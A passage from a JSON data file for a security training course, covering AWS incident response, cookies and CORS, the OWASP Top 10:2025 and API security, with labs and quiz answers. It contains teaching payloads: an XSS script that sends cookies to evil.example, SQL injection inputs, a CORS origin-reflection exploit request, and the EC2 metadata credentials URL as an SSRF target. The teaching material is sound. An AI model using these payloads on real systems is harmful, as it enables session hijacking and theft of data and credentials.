        "code": "aws ec2 create-snapshot --volume-id vol-0abc --description \"IR-2026-014 evidence\" \\\n  --tag-specifications 'ResourceType=snapshot,Tags=[{Key=Incident,Value=IR-2026-014}]'\naws ec2 modify-instance-attribute --instance-id i-0abc --groups sg-isolation\naws ec2 create-tags --resources i-0abc --tags Key=Status,Value=Quarantined",
        "lang": "bash"
      },
      {
        "h": "Eradication, recovery and lessons learned"
      },
      "Eradication removes everything the attacker added: users, keys, roles, Lambda functions, EC2 instances in other Regions, changed policies. Assume persistence exists until you have checked every Region. Recovery means rebuilding from known-good images and infrastructure code rather than cleaning a compromised server, rotating secrets the attacker could have seen, and watching closely for a return. The post-incident review is **blameless**: it finds the root causes (why was the key in a public repo; why did nobody see it for three days) and produces tracked actions. You will write formal RCAs (root cause analyses) in the final phase.",
      {
        "h": "Tools: traditional, current and AI-era"
      },
      "Traditional: the AWS CLI, Athena, and manual evidence handling with chain-of-custody notes. Current: Amazon Detective for investigation, **AWS Security Incident Response** (a 2024 service offering triage, case management and access to the AWS Customer Incident Response Team), Systems Manager Automation and Step Functions for automated playbooks (Detection phase), and open-source collectors. AI-era: assistants that summarise a CloudTrail timeline or draft the incident report. Use them to go faster, but verify every claim against the raw logs, and never paste sensitive incident data into an unapproved public AI tool.",
      "Common mistakes to avoid:",
      {
        "ul": [
          "Terminating the instance first, destroying evidence.",
          "Deleting the leaked key before recording what it did.",
          "Containing only one Region and missing resources the attacker created elsewhere.",
          "No pre-built IR access, so responders wait hours for permissions.",
          "Missing regulatory deadlines because legal was told late."
        ]
      }
    ],
    "terms": [
      [
        "Incident response (IR)",
        "The organised process for preparing for, detecting, containing and recovering from security incidents."
      ],
      [
        "NIST SP 800-61",
        "A US National Institute of Standards and Technology guide to incident handling; Revision 3 (2025) aligns it with the Cybersecurity Framework 2.0."
      ],
      [
        "NIST CSF 2.0",
        "The NIST Cybersecurity Framework version 2.0, organising security into six functions: govern, identify, protect, detect, respond and recover."
      ],
      [
        "Playbook",
        "Documented, tested steps for handling a specific type of incident."
      ],
      [
        "Break-glass account",
        "An emergency access account used only when normal access paths fail, protected and closely monitored."
      ],
      [
        "Forensics account",
        "An isolated AWS account used to store and analyse evidence such as copied snapshots."
      ],
      [
        "Containment",
        "Actions that stop an incident from spreading or causing more damage, such as isolating an instance or disabling a key."
      ],
      [
        "Eradication",
        "Removing the attacker's access and anything they created, such as backdoor users or malware."
      ],
      [
        "Persistence",
        "Techniques an attacker uses to keep access, such as creating new users, keys or roles."
      ],
      [
        "Isolation security group",
        "A security group with no inbound or outbound rules used to cut a compromised instance off from the network."
      ],
      [
        "Revoke active sessions",
        "An IAM console action that denies all requests from a role's temporary credentials issued before a chosen time."
      ],
      [
        "Chain of custody",
        "A record of who collected, handled and stored each piece of evidence and when, so it can be trusted later."
      ],
      [
        "Tabletop exercise",
        "A discussion-based drill where a team walks through a simulated incident to test plans and roles."
      ],
      [
        "Blameless post-incident review",
        "A review focused on system and process causes rather than blaming individuals, so people report problems openly."
      ],
      [
        "AWS Security Incident Response",
        "An AWS service launched in 2024 that helps triage findings, manage cases and engage the AWS Customer Incident Response Team."
      ]
    ],
    "lab": {
      "title": "Leaked access key drill",
      "cost": "Free",
      "steps": [
        "In your sandbox account with a trail enabled (Logging topic), create an IAM user `ir-victim` with ReadOnlyAccess and an access key. Configure it as profile `victim`.",
        "Play attacker for five minutes with that profile: `aws sts get-caller-identity`, `aws s3 ls`, `aws ec2 describe-instances --region us-east-1`, `aws iam list-users`, and try `aws iam create-user --user-name backdoor` (it should fail).",
        "Switch to your admin profile. Contain: `aws iam update-access-key --user-name ir-victim --access-key-id <key> --status Inactive`. Do not delete it yet.",
        "Wait about 15 minutes for delivery, then build the timeline in Athena using the query from this topic with the key ID, or use CloudTrail Event history filtered by AWS access key.",
        "Write a short incident report: summary, timeline (UTC and IST), what the attacker accessed, what failed, containment time, root cause (pretend the key was committed to GitHub), and three actions.",
        "Write the matching playbook as a numbered checklist in a text file so you can reuse it.",
        "Eradicate: delete the key and the ir-victim user. Check with `aws iam list-users` that no unexpected users exist."
      ],
      "verify": "Your timeline lists each attacker call including the failed CreateUser with its AccessDenied error code, and the key shows Inactive before deletion."
    },
    "resources": [
      {
        "t": "AWS Security Incident Response Guide (whitepaper)",
        "u": "https://docs.aws.amazon.com/whitepapers/latest/aws-security-incident-response-guide/aws-security-incident-response-guide.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Incident response (AWS Well-Architected security pillar)",
        "u": "https://docs.aws.amazon.com/wellarchitected/latest/security-pillar/incident-response.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "AWS incident response playbooks (aws-samples)",
        "u": "https://github.com/aws-samples/aws-incident-response-playbooks",
        "k": "Tool",
        "free": true
      },
      {
        "t": "NIST SP 800-61 Rev. 3: Incident Response Recommendations and Considerations for Cybersecurity Risk Management",
        "u": "https://csrc.nist.gov/pubs/sp/800/61/r3/final",
        "k": "Docs",
        "free": true
      },
      {
        "t": "What is AWS Security Incident Response?",
        "u": "https://docs.aws.amazon.com/security-ir/latest/userguide/what-is.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Stratus Red Team (attack simulation for drills)",
        "u": "https://github.com/DataDog/stratus-red-team",
        "k": "Tool",
        "free": true
      }
    ],
    "check": [
      {
        "q": "Walk me through how you would respond to an AWS access key found in a public GitHub repository.",
        "a": "Deactivate the key immediately but do not delete it, then build a CloudTrail timeline of everything it did since it was committed, across all Regions. Look for persistence such as new users, keys, roles and resources, remove them, and rotate any secrets the key could read. Then find the root cause, add secrets scanning and move the workload to roles with temporary credentials, and report according to company and regulatory rules."
      },
      {
        "q": "Why not just terminate a compromised EC2 instance?",
        "a": "Terminating destroys evidence: memory, the root volume if delete-on-termination is set, and running processes that show what the attacker did. First snapshot the volumes, capture memory if needed, record metadata, and isolate the instance with a no-rules security group and remove it from load balancers. Terminate only after evidence is preserved and the investigation no longer needs it."
      },
      {
        "q": "How do you contain stolen temporary credentials from an IAM role?",
        "a": "You cannot delete temporary credentials, so use the role's Revoke active sessions action, which adds a policy denying all actions for sessions issued before now. Legitimate workloads will get new credentials automatically. Then find and fix how they were stolen, for example by enforcing IMDSv2 and fixing an SSRF bug."
      },
      {
        "q": "What should be ready before any incident happens in an AWS organisation?",
        "a": "Centralised, protected logs; detection with alert routing to an on-call person; pre-provisioned IR roles and a break-glass path; a separate forensics account; tested playbooks for the common scenarios; a contact list including legal; and knowledge of regulatory clocks like CERT-In's 6 hours and DPDP breach intimation. Practise with tabletop exercises and simulations."
      },
      {
        "q": "Your isolation security group has no rules, but the compromised instance still keeps an existing outbound connection. Why?",
        "a": "Security groups track existing connections, and changing the group does not always cut tracked flows immediately. Add a deny-all network ACL on the subnet, which is stateless and drops packets at once, or move the instance to an isolated subnet. This is why playbooks often use both controls."
      }
    ]
  },
  "w-web": {
    "bg": "HTTP was designed in the early 1990s to fetch documents and is stateless: each request stands alone, with no memory of the last one. Logging in, shopping carts and online banking needed state, so Netscape introduced cookies in 1994, and sessions were built on top of them. Browsers then needed rules to stop one website from reading another site's data, which became the same-origin policy, and later CORS (Cross-Origin Resource Sharing, standardised around 2014) to relax it safely for modern apps that call APIs on other domains. Nearly every web attack, from session hijacking to CSRF to CORS misconfiguration, abuses these mechanisms, so you cannot test or defend web apps without understanding them in detail.",
    "explain": [
      "The Networking topic covered TCP, DNS and the basics of HTTP and TLS. This topic is about how a web application uses HTTP to remember who you are, and how the browser decides what one site may do to another.",
      {
        "h": "An HTTP request and response, read closely"
      },
      {
        "code": "POST /api/login HTTP/1.1\nHost: shop.example.in\nContent-Type: application/json\nOrigin: https://shop.example.in\nCookie: lang=en\n\n{\"email\":\"asha@example.in\",\"password\":\"...\"}\n\nHTTP/1.1 200 OK\nSet-Cookie: session=8f3c...e21; Path=/; Secure; HttpOnly; SameSite=Lax; Max-Age=3600\nContent-Type: application/json\nStrict-Transport-Security: max-age=31536000; includeSubDomains\n\n{\"name\":\"Asha\"}",
        "lang": "http"
      },
      "A request has a **method** (GET reads, POST creates or submits, PUT and PATCH update, DELETE removes), a path, **headers** and an optional body. The response has a **status code** (2xx success, 3xx redirect, 4xx client error such as 401 unauthenticated, 403 forbidden, 404 not found, 5xx server error), headers and a body. As a tester you will read and change these raw messages all day in an intercepting proxy such as Burp Suite or OWASP ZAP.",
      {
        "h": "Cookies and their security attributes"
      },
      "A **cookie** is a small name-value pair the server asks the browser to store with `Set-Cookie`. The browser then sends it back automatically on every matching request. Because it is automatic, cookies are powerful and dangerous. The attributes matter:",
      {
        "ul": [
          "`Secure`: only send over HTTPS, so it cannot be sniffed on plain HTTP.",
          "`HttpOnly`: JavaScript cannot read it via `document.cookie`, which limits theft through cross-site scripting (XSS).",
          "`SameSite`: controls whether the cookie is sent on requests coming from other sites. `Strict` never sends it cross-site, `Lax` sends it only on top-level navigation with safe methods like a GET link click, `None` always sends it (and requires Secure). Modern browsers treat cookies without the attribute as Lax by default, though details vary by browser.",
          "`Domain` and `Path`: which hosts and paths receive it. Setting `Domain=example.in` shares it with every subdomain, including a forgotten or compromised one.",
          "`Max-Age` or `Expires`: how long it lives. With neither, it is a session cookie deleted when the browser closes.",
          "Prefixes: a cookie named with `__Host-` must be Secure, have Path=/ and no Domain, which locks it to one exact host."
        ]
      },
      {
        "h": "Sessions and tokens"
      },
      "In **server-side sessions**, after login the server creates a random, unguessable **session ID**, stores the user's data against it on the server (memory, Redis, DynamoDB), and sends only the ID in a cookie. In **token-based** designs, the server gives the client a signed token, often a JWT (covered in Authentication), which the client sends in an `Authorization: Bearer` header. Either way, whoever holds the ID or token **is** the user to the server, so the main threats are:",
      {
        "ul": [
          "**Session hijacking**: stealing the ID through XSS, logs, URLs or an insecure network.",
          "**Session fixation**: the attacker gets the victim to log in with an ID the attacker already knows. Fix: issue a new session ID at login.",
          "**Weak lifecycle**: sessions that never expire, or logout that only deletes the browser cookie while the server still accepts the old ID."
        ]
      },
      {
        "h": "Same-origin policy and CORS"
      },
      "An **origin** is the scheme, host and port together: `https://shop.example.in:443`. The **same-origin policy (SOP)** in browsers lets a page send many kinds of requests to other origins (forms, images, scripts) but stops its JavaScript from **reading** responses from a different origin. That is why a malicious site cannot simply read your bank balance with `fetch`.",
      "**CORS** lets a server opt in to cross-origin reads. The browser sends an `Origin` header; the server replies with `Access-Control-Allow-Origin` naming the allowed origin. For requests that are not \"simple\" (for example JSON bodies or custom headers), the browser first sends a **preflight** `OPTIONS` request asking permission. If the server also sends `Access-Control-Allow-Credentials: true`, the browser includes cookies and lets the page read the response.",
      "The dangerous misconfiguration is a server that **reflects any Origin** back with credentials allowed:",
      {
        "code": "GET /api/account HTTP/1.1\nHost: shop.example.in\nOrigin: https://evil.example\nCookie: session=8f3c...e21\n\nHTTP/1.1 200 OK\nAccess-Control-Allow-Origin: https://evil.example\nAccess-Control-Allow-Credentials: true\n\n{\"email\":\"asha@example.in\",\"phone\":\"98xxxxxx10\"}",
        "lang": "http"
      },
      "Now any website the victim visits while logged in can read their account data. Fix: an exact allow-list of trusted origins, never reflecting arbitrary input, and never trusting the `null` origin. Remember: CORS is a relaxation of SOP, not a protection, and it does nothing against non-browser clients like curl.",
      {
        "h": "CSRF and security headers"
      },
      "**Cross-site request forgery (CSRF)** abuses automatic cookies: a malicious page makes the victim's browser submit a state-changing request (change email, transfer money) to a site where they are logged in. Defences: SameSite cookies, an unpredictable **anti-CSRF token** checked on every state-changing request, and never changing state with GET. Useful response headers: `Strict-Transport-Security` (HSTS: always use HTTPS), `Content-Security-Policy` (CSP: which sources scripts may load from, a strong XSS mitigation), `X-Content-Type-Options: nosniff`, and `frame-ancestors` in CSP (or `X-Frame-Options`) against clickjacking.",
      {
        "h": "Common mistakes"
      },
      {
        "ul": [
          "Session cookies without Secure, HttpOnly and SameSite.",
          "Session IDs or tokens in URLs, where they leak into logs and Referer headers.",
          "CORS that reflects any origin, or `*` used on authenticated APIs.",
          "Logout or password change that does not invalidate server-side sessions.",
          "Trusting client-side checks; anything in the browser can be changed with a proxy."
        ]
      }
    ],
    "terms": [
      [
        "Stateless protocol",
        "A protocol where each request is independent and the server keeps no memory of previous requests by default."
      ],
      [
        "HTTP method",
        "The verb of a request, such as GET, POST, PUT, PATCH or DELETE, that says what action is intended."
      ],
      [
        "Status code",
        "A three-digit number in an HTTP response showing the result, such as 200 OK, 302 redirect, 403 forbidden or 500 server error."
      ],
      [
        "Cookie",
        "A small piece of data a server asks the browser to store and send back automatically on later requests."
      ],
      [
        "HttpOnly",
        "A cookie attribute that stops JavaScript in the page from reading the cookie."
      ],
      [
        "SameSite",
        "A cookie attribute (Strict, Lax or None) controlling whether the cookie is sent on requests started by other sites."
      ],
      [
        "Session ID",
        "A random value that identifies a logged-in user's server-side session; holding it means acting as that user."
      ],
      [
        "Session fixation",
        "An attack where the victim is made to use a session ID the attacker already knows, so the attacker shares the session after login."
      ],
      [
        "Origin",
        "The combination of scheme, host and port of a URL, used by browsers to separate websites."
      ],
      [
        "Same-origin policy (SOP)",
        "The browser rule that stops scripts on one origin from reading responses from another origin."
      ],
      [
        "CORS",
        "Cross-Origin Resource Sharing: HTTP headers that let a server allow specific other origins to read its responses in the browser."
      ],
      [
        "Preflight request",
        "An OPTIONS request the browser sends before certain cross-origin requests to ask the server whether they are allowed."
      ],
      [
        "CSRF",
        "Cross-site request forgery: tricking a logged-in user's browser into sending an unwanted state-changing request to a site."
      ],
      [
        "XSS",
        "Cross-site scripting: injecting attacker-controlled JavaScript into a page that other users load. Covered in depth in the OWASP Top 10 topic."
      ],
      [
        "Content Security Policy (CSP)",
        "A response header that tells the browser which sources of scripts, styles and frames are allowed, limiting XSS and clickjacking."
      ]
    ],
    "lab": {
      "title": "Watch sessions and exploit a CORS bug with Burp",
      "cost": "Free",
      "steps": [
        "Download Burp Suite Community Edition from portswigger.net (free) and create a free PortSwigger Web Security Academy account. Ask before installing anything on a work laptop; use your own machine.",
        "Open Burp's built-in browser (Proxy, Intercept, Open browser) and visit any Academy lab. In Proxy, HTTP history, find the response with Set-Cookie and note which attributes the session cookie has.",
        "In your normal browser, open developer tools (F12), Application or Storage tab, Cookies, on a site you use, and list cookies missing Secure, HttpOnly or SameSite.",
        "Run the Academy lab \"CORS vulnerability with basic origin reflection\". Send the /accountDetails request to Repeater, add `Origin: https://example.com` and confirm the response reflects it with Access-Control-Allow-Credentials: true.",
        "Use the exploit server in the lab to host the fetch script from the lab's solution, deliver it to the victim and read the admin's API key from the access log. Submit it to solve the lab.",
        "Do the Academy lab \"CSRF vulnerability with no defenses\" and write in two sentences which cookie or token setting would have stopped it.",
        "Write down a fix for the CORS lab as server pseudo-code: an exact allow-list check before setting Access-Control-Allow-Origin."
      ],
      "verify": "Both Academy labs show as solved in your account, and you can explain which response headers made the CORS attack possible."
    },
    "resources": [
      {
        "t": "An overview of HTTP (MDN)",
        "u": "https://developer.mozilla.org/en-US/docs/Web/HTTP/Overview",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Using HTTP cookies (MDN)",
        "u": "https://developer.mozilla.org/en-US/docs/Web/HTTP/Cookies",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Same-origin policy (MDN)",
        "u": "https://developer.mozilla.org/en-US/docs/Web/Security/Same-origin_policy",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Cross-Origin Resource Sharing (CORS) (MDN)",
        "u": "https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Web Security Academy: CORS",
        "u": "https://portswigger.net/web-security/cors",
        "k": "Lab",
        "free": true
      },
      {
        "t": "OWASP Session Management Cheat Sheet",
        "u": "https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "OWASP Cross-Site Request Forgery Prevention Cheat Sheet",
        "u": "https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "Burp Suite Community Edition download",
        "u": "https://portswigger.net/burp/communitydownload",
        "k": "Tool",
        "free": true
      }
    ],
    "check": [
      {
        "q": "Explain what HttpOnly, Secure and SameSite each protect against.",
        "a": "Secure stops the cookie being sent over plain HTTP, protecting it from network sniffing. HttpOnly stops JavaScript reading it, so an XSS bug cannot simply steal the session cookie. SameSite limits sending the cookie on requests started by other sites, which is the main browser-level defence against CSRF."
      },
      {
        "q": "Does the same-origin policy stop CSRF? Why or why not?",
        "a": "No. SOP stops a malicious page from reading responses from another origin, but it does not stop the browser sending the request, and cookies are attached automatically. CSRF only needs the request to be sent, not the response read. Defences are SameSite cookies, anti-CSRF tokens and not changing state with GET."
      },
      {
        "q": "An API returns Access-Control-Allow-Origin set to whatever Origin the request sent, with Allow-Credentials true. What is the impact?",
        "a": "Any website can make a logged-in victim's browser call the API with their cookies and read the response, so attackers can steal personal data, API keys or CSRF tokens. The fix is an exact allow-list of trusted origins and not allowing credentials for origins outside it. Wildcard origins cannot be combined with credentials by browsers, which is why developers reflect the origin instead, creating this bug."
      },
      {
        "q": "What is session fixation and how do you prevent it?",
        "a": "The attacker sets or learns a session ID, gets the victim to log in using it, and then uses the same ID to act as the victim. Prevention is to generate a brand-new session ID when the user authenticates or changes privilege, and to reject session IDs supplied in URLs."
      },
      {
        "q": "A user logs out, but a copied session cookie still works afterwards. What is wrong?",
        "a": "Logout only deleted the cookie in the browser and did not invalidate the session on the server. The server must destroy or mark the session invalid at logout, password change and after idle and absolute timeouts. For stateless tokens like JWTs, use short expiry plus a revocation or refresh-token strategy."
      }
    ]
  },
  "w-owasp": {
    "bg": "The Open Worldwide Application Security Project (OWASP, a non-profit founded in 2001) publishes the OWASP Top 10, an awareness document listing the most critical web application security risk categories. It first appeared in 2003 and has been updated every few years using vulnerability data contributed by testing companies plus a survey of practitioners. The current edition is the OWASP Top 10:2025, the eighth edition, which replaced the 2021 list. Interviewers, auditors and secure-coding policies refer to it constantly, so you should be able to name each category, show an example attack, and explain the fix. It is a starting point for awareness, not a complete testing standard; for that OWASP has the ASVS and the Web Security Testing Guide.",
    "explain": [
      {
        "h": "The 2025 list and what changed from 2021"
      },
      {
        "ul": [
          "**A01:2025 Broken Access Control**: still number 1. Server-Side Request Forgery (SSRF), a separate category (A10) in 2021, has been merged into it.",
          "**A02:2025 Security Misconfiguration**: up from 5th.",
          "**A03:2025 Software Supply Chain Failures**: new; it expands 2021's A06 Vulnerable and Outdated Components to cover compromises of dependencies, build systems and distribution.",
          "**A04:2025 Cryptographic Failures**: down from 2nd.",
          "**A05:2025 Injection**: down from 3rd; still includes cross-site scripting (XSS).",
          "**A06:2025 Insecure Design**: down from 4th.",
          "**A07:2025 Authentication Failures**: renamed from Identification and Authentication Failures.",
          "**A08:2025 Software or Data Integrity Failures**: same position.",
          "**A09:2025 Security Logging and Alerting Failures**: renamed from Logging and Monitoring Failures, stressing that logs without alerts do not help.",
          "**A10:2025 Mishandling of Exceptional Conditions**: new; covers improper error handling, logic errors and systems that **fail open**."
        ]
      },
      "Each category groups many **CWEs** (Common Weakness Enumeration IDs, MITRE's catalogue of weakness types). The list is built mostly from contributed testing data, with some categories chosen by a community survey because data describes the past and can miss emerging risks.",
      {
        "h": "A01 Broken Access Control, including SSRF"
      },
      "Access control means enforcing what an authenticated user is allowed to do. Classic bug: **IDOR** (insecure direct object reference). If `GET /api/orders/1043` returns your order, try `/api/orders/1044`; if you see someone else's, the server checked that you are logged in but not that the order is yours. Other forms: normal users reaching `/admin` functions, changing a `role` field in a request, or missing checks on PUT and DELETE. Fix: deny by default and check ownership and permission on the server for every request, ideally in one shared place.",
      "**SSRF** happens when the server fetches a URL the user controls, so an attacker makes the server request internal addresses. In AWS the classic target is the instance metadata service at `http://169.254.169.254/latest/meta-data/iam/security-credentials/`, which returns the instance role's temporary credentials; this was central to the 2019 Capital One breach. Fix: allow-list destinations, block internal and link-local ranges after DNS resolution, and enforce **IMDSv2**, which requires a session token obtained with a PUT request that typical SSRF bugs cannot send.",
      {
        "h": "A02 to A04: configuration, supply chain and cryptography"
      },
      "**Security misconfiguration**: default passwords, verbose error pages with stack traces, directory listing, unnecessary features enabled, missing security headers, and cloud storage left public (S3 security topic). **Software supply chain failures**: using a library with a known CVE (Log4Shell in Log4j 2, CVE-2021-44228, is the famous case), malicious or typosquatted packages, and compromised build pipelines. You will tackle this with SCA tools and the Supply chain topic later. **Cryptographic failures**: sensitive data sent without TLS, passwords stored with fast hashes like MD5 or SHA-1 instead of a slow password hash (Argon2id, scrypt, bcrypt), hard-coded keys, and weak randomness for tokens.",
      {
        "h": "A05 Injection"
      },
      "Injection happens when untrusted input is mixed into a command or query as code. **SQL injection** example:",
      {
        "code": "# Vulnerable (Python)\nquery = \"SELECT * FROM users WHERE email = '\" + email + \"' AND pwd_hash = '\" + h + \"'\"\n# Input:  email = admin@example.in' --\n# Result: SELECT * FROM users WHERE email = 'admin@example.in' --' AND pwd_hash = '...'\n#         (the rest is a comment, so the password check disappears)\n\n# Fixed: parameterised query\ncur.execute(\"SELECT * FROM users WHERE email = %s AND pwd_hash = %s\", (email, h))",
        "lang": "python"
      },
      "**Cross-site scripting (XSS)** is injection into HTML: if a comment like `<script>fetch('https://evil.example/?c='+document.cookie)</script>` is stored and shown to other users without encoding, it runs in their browsers. Types: reflected, stored and DOM-based. Fix with context-aware output encoding (templating engines do this by default), avoiding dangerous sinks like `innerHTML`, and a Content Security Policy. Other injection types: OS command, LDAP, NoSQL, template injection.",
      {
        "h": "A06 to A10"
      },
      "**Insecure design**: flaws in the logic itself, such as a password reset that relies on guessable security questions or no limit on how many OTP guesses are allowed. It is prevented by threat modelling (later topic), not by code fixes alone. **Authentication failures**: credential stuffing with no rate limiting, weak passwords allowed, missing MFA, session IDs not rotated. **Software or data integrity failures**: insecure deserialisation, auto-updates without signature checks, trusting unsigned data from clients. **Logging and alerting failures**: no logs of logins and access-control failures, or logs that nobody alerts on. **Mishandling of exceptional conditions**: errors that leak internal details, or code that fails open, for example a check like this:",
      {
        "code": "try:\n    allowed = authz_service.check(user, resource)\nexcept Exception:\n    allowed = True   # fails open: if the auth service is down, everyone is allowed\n# Correct: on error, deny and log",
        "lang": "python"
      },
      {
        "h": "Using the Top 10 well"
      },
      "The Top 10 is for awareness and prioritisation. For testing use the OWASP Web Security Testing Guide (WSTG); for requirements use ASVS (covered in Secure code review); for developer fixes use the OWASP Cheat Sheet Series. Practise on deliberately vulnerable apps: OWASP Juice Shop and PortSwigger Web Security Academy. In the AI era, OWASP also publishes a separate Top 10 for LLM applications (AI phase), and AI coding assistants can produce the same old bugs, so these categories matter more, not less."
    ],
    "terms": [
      [
        "OWASP",
        "Open Worldwide Application Security Project: a non-profit that produces free application security standards, tools and guides."
      ],
      [
        "CWE",
        "Common Weakness Enumeration: MITRE's catalogue of software weakness types, such as CWE-89 for SQL injection."
      ],
      [
        "Broken access control",
        "Failures to enforce what an authenticated user is allowed to do, letting them see or change things they should not."
      ],
      [
        "IDOR",
        "Insecure direct object reference: accessing another user's data by changing an identifier because the server does not check ownership."
      ],
      [
        "SSRF",
        "Server-side request forgery: making a server send requests to destinations the attacker chooses, often internal systems."
      ],
      [
        "Instance metadata service (IMDS)",
        "An HTTP endpoint at 169.254.169.254 inside EC2 that gives an instance its configuration and role credentials."
      ],
      [
        "IMDSv2",
        "The session-token-based version of the EC2 metadata service, which blocks most SSRF-based credential theft."
      ],
      [
        "Injection",
        "A flaw where untrusted input is interpreted as part of a command or query."
      ],
      [
        "SQL injection",
        "Injection into a database query, letting attackers read, change or delete data or bypass logins."
      ],
      [
        "Parameterised query",
        "A query where user input is passed separately from the SQL text, so it is always treated as data, never code."
      ],
      [
        "Output encoding",
        "Converting special characters into a safe form for the context (HTML, attribute, JavaScript, URL) before showing user input."
      ],
      [
        "Credential stuffing",
        "Trying username and password pairs leaked from other sites against a login, relying on password reuse."
      ],
      [
        "Insecure deserialisation",
        "Turning untrusted serialised data back into objects in a way that lets attackers run code or change logic."
      ],
      [
        "Fail open",
        "When an error or outage causes a security check to allow access instead of denying it."
      ],
      [
        "Password hashing",
        "Storing a slow, salted one-way hash (such as Argon2id or bcrypt) of a password instead of the password itself."
      ]
    ],
    "lab": {
      "title": "Exploit and explain five Top 10 categories in Juice Shop and the Academy",
      "cost": "Free",
      "steps": [
        "Run OWASP Juice Shop. The easiest free option is the official Docker image if you already have Docker (`docker run --rm -p 3000:3000 bkimminich/juice-shop`); otherwise follow the other options in the Pwning OWASP Juice Shop guide. Do not install anything on a work machine. Browse to http://localhost:3000 with Burp's browser.",
        "Find the Score Board (a hidden page; it is the first challenge) to track progress.",
        "A05 Injection: log in as admin by entering `' OR 1=1--` as the email with any password. Note the request in Burp.",
        "A01 Broken Access Control: while logged in as a normal user, view another user's basket by changing the basket ID in the `/rest/basket/<id>` request in Repeater.",
        "A05 XSS: solve the DOM XSS challenge by searching for `<iframe src=\"javascript:alert(`xss`)\">`.",
        "A01 SSRF: in Web Security Academy, solve \"Basic SSRF against the local server\".",
        "A02 Misconfiguration: in Juice Shop find an exposed directory listing (hint: try /ftp) and an error page that leaks stack traces.",
        "For each of the five, write three lines: what you did, which 2025 category and CWE it maps to, and the code-level fix."
      ],
      "verify": "The Juice Shop score board shows the solved challenges, the Academy SSRF lab is solved, and you have a five-entry table mapping each exploit to its 2025 category and fix."
    },
    "resources": [
      {
        "t": "OWASP Top 10:2025",
        "u": "https://top10.owasp.org/2025/",
        "k": "Docs",
        "free": true
      },
      {
        "t": "OWASP Top 10:2025 Introduction (what changed)",
        "u": "https://top10.owasp.org/2025/0x00_2025-Introduction/",
        "k": "Docs",
        "free": true
      },
      {
        "t": "OWASP Top 10:2021 (previous edition)",
        "u": "https://owasp.org/Top10/2021/",
        "k": "Docs",
        "free": true
      },
      {
        "t": "OWASP Cheat Sheet Series",
        "u": "https://cheatsheetseries.owasp.org/",
        "k": "Docs",
        "free": true
      },
      {
        "t": "OWASP Juice Shop",
        "u": "https://owasp.org/www-project-juice-shop/",
        "k": "Lab",
        "free": true
      },
      {
        "t": "Pwning OWASP Juice Shop (official guide)",
        "u": "https://pwning.owasp-juice.shop/",
        "k": "Book",
        "free": true
      },
      {
        "t": "Web Security Academy: all labs",
        "u": "https://portswigger.net/web-security/all-labs",
        "k": "Lab",
        "free": true
      },
      {
        "t": "Web Security Academy: SSRF",
        "u": "https://portswigger.net/web-security/ssrf",
        "k": "Lab",
        "free": true
      }
    ],
    "check": [
      {
        "q": "Name the OWASP Top 10:2025 categories and two changes from 2021.",
        "a": "Broken Access Control, Security Misconfiguration, Software Supply Chain Failures, Cryptographic Failures, Injection, Insecure Design, Authentication Failures, Software or Data Integrity Failures, Security Logging and Alerting Failures, and Mishandling of Exceptional Conditions. Changes include SSRF being merged into Broken Access Control, Software Supply Chain Failures replacing and widening Vulnerable and Outdated Components, and the new Mishandling of Exceptional Conditions category."
      },
      {
        "q": "Explain IDOR with an example and the correct fix.",
        "a": "An app serves invoices at /invoices/5001 and only checks that the user is logged in, so changing the number to 5002 shows another customer's invoice. The fix is a server-side authorisation check on every request that the object belongs to, or is shared with, the current user, usually by querying with both the object ID and the user ID. Random IDs make guessing harder but are not a fix on their own."
      },
      {
        "q": "Why is SSRF especially dangerous in AWS, and how do you defend against it?",
        "a": "An SSRF bug on an EC2-hosted app can request the instance metadata service and obtain the instance role's temporary credentials, which the attacker then uses from anywhere. Defend by enforcing IMDSv2 on all instances, giving instance roles least privilege, validating and allow-listing outbound URLs in the app, and blocking internal ranges. GuardDuty can detect the stolen credentials being used outside AWS."
      },
      {
        "q": "A developer says they escape single quotes to stop SQL injection. Is that enough?",
        "a": "No. Manual escaping is easy to get wrong, depends on the database and character set, and does not cover numeric contexts or identifiers. The correct fix is parameterised queries or a safe ORM, plus least-privilege database accounts. Input validation is a useful extra layer, not the main defence."
      },
      {
        "q": "Give an example of A10 Mishandling of Exceptional Conditions.",
        "a": "An authorisation check that catches any exception and allows the request, so when the authorisation service times out, every user is let through. Another is a payment flow where an error midway leaves an order marked paid. The fix is to fail closed, handle errors explicitly, keep transactions consistent and log the error without exposing internal details to users."
      }
    ]
  },
  "w-api": {
    "bg": "Modern applications are mostly APIs: mobile apps, single-page web apps, partner integrations and microservices all talk to back ends through REST, GraphQL or gRPC interfaces. APIs expose data and business logic directly, often with less human-facing protection than a web page, and attackers simply call them with scripts. Large API breaches have repeatedly come from simple flaws such as returning other users' records when an ID is changed. OWASP published a dedicated API Security Top 10 in 2019 and updated it in 2023. In cloud roles you will review API Gateway and Lambda designs, so you must know how APIs fail and which controls belong in the gateway versus in the code.",
    "explain": [
      "The Web topic covered HTTP, sessions and CORS; the OWASP Top 10 topic covered injection and access control in general. APIs share those problems but have their own patterns, because the client is a program and the attacker can send any request directly.",
      {
        "h": "API styles in one minute"
      },
      {
        "ul": [
          "**REST**: resources at URLs, HTTP methods as verbs, usually JSON. `GET /api/v1/users/42`.",
          "**GraphQL**: one endpoint (`/graphql`); the client sends a query describing exactly which fields it wants. Flexible, but a single query can request huge nested data.",
          "**gRPC**: binary Protocol Buffers over HTTP/2, common between microservices.",
          "An **OpenAPI** (formerly Swagger) specification describes a REST API's endpoints and fields. Testers love finding one, because it is a map of the whole attack surface."
        ]
      },
      {
        "h": "The OWASP API Security Top 10 (2023)"
      },
      {
        "ul": [
          "**API1 Broken Object Level Authorization (BOLA)**: changing an object ID to reach someone else's data. The API version of IDOR and the most common API flaw.",
          "**API2 Broken Authentication**: weak login, token or password-reset logic, missing rate limits on login or OTP.",
          "**API3 Broken Object Property Level Authorization**: returning fields the user should not see (excessive data exposure) or accepting fields they should not set (mass assignment).",
